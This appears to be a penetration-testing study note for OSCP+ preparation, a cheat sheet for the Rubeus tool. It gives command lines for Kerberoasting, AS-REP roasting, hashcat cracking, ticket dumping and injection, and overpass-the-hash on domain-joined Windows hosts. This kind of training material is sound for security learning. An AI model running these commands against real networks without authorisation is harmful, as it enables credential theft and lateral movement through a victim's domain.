# Rubeus

## When

You have a shell on a domain-joined Windows host and need to work with Kerberos: roast accounts, dump or inject tickets, request a TGT from a hash.

## Goal

Do from Windows what Impacket does from Kali, when the host is the only place you can run code.

## Usage

```powershell
.\Rubeus.exe
```

> With no argument it prints the available commands. The ones that matter for OSCP+ are below.

## Kerberoasting

```powershell
.\Rubeus.exe kerberoast /outfile:kerb.hash
.\Rubeus.exe kerberoast /user:<target-user> /nowrap
```

> `/nowrap` keeps each hash on one line, so it survives copy-paste. `/user:` targets a single account.

```shell
hashcat -m 13100 kerb.hash <wordlist> -r <rule>
```

> Full technique: [[OSCP/TTP/🗄️ Active Directory/Credential Access/Kerberoasting|Kerberoasting]].

## AS-REP Roasting

```powershell
.\Rubeus.exe asreproast /nowrap
.\Rubeus.exe asreproast /format:hashcat /outfile:asrep.hash
```

```shell
hashcat -m 18200 asrep.hash <wordlist> -r <rule>
```

> Only works on accounts with pre-authentication disabled. Full technique: [[AS-REP Roasting|AS-REP Roasting]].

## Tickets

### Dump

```powershell
.\Rubeus.exe dump /nowrap
.\Rubeus.exe dump /service:krbtgt /nowrap
```

> Lists the tickets in memory as base64. `/service:krbtgt` filters to TGTs only.

### Inject

```powershell
.\Rubeus.exe ptt /ticket:<base64>
.\Rubeus.exe ptt /ticket:<ticket.kirbi>
```

> `ptt` accepts both base64 and a `.kirbi` file. Check with `klist`.

### Sacrificial process

```powershell
.\Rubeus.exe createnetonly /program:"C:\Windows\System32\cmd.exe" /show
```

> Creates a new logon session with a blank credential and opens a process in it. Inject the ticket there, then use PowerShell Remoting from that window without touching your own session.

> Full technique: [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass The Ticket|Pass The Ticket]].

## Overpass-the-hash

```powershell
.\Rubeus.exe asktgt /user:<user> /rc4:<ntlm> /ptt
.\Rubeus.exe asktgt /user:<user> /password:'<pass>' /ptt
```

> Requests a TGT with the NTLM hash (or password) and injects it. This is overpass-the-hash from Windows: the hash becomes a Kerberos ticket.

```powershell
.\Rubeus.exe asktgt /user:<user> /rc4:<ntlm> /ptt /opsec
```

> `/opsec` avoids the default RC4 downgrade where possible. Optional.

## Useful commands

```text
kerberoast        request TGS for SPN accounts
asreproast        request AS-REP for pre-auth-disabled accounts
dump              list tickets in memory
ptt               inject a ticket
createnetonly     new logon session with a blank credential
asktgt            request a TGT from a hash or password
tgtdeleg          get a TGT for the current user (delegation trick)
hash              compute NTLM/AES hashes from a password
```

> `golden` and `silver` exist in Rubeus too, but the notes use Mimikatz and Impacket for those: [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Golden Ticket|Golden Ticket]], [[Silver Ticket|Silver Ticket]].

## Next

| Finding | Go to |
| --- | --- |
| Kerberoast hash | `hashcat -m 13100` |
| AS-REP hash | `hashcat -m 18200` |
| TGT in memory | `klist`, then use the session |
| Need the same from Kali | [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/Tools/Impacket Tools\|Impacket Tools]] |

## Related

- [[OSCP/TTP/🗄️ Active Directory/Credential Access/Kerberoasting|Kerberoasting]]
- [[AS-REP Roasting|AS-REP Roasting]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass The Ticket|Pass The Ticket]]
- [[OSCP/TTP/🗄️ Active Directory/Credential Access/Tools/Mimikatz|Mimikatz]]
- [[Notes Theory|Notes Theory]]
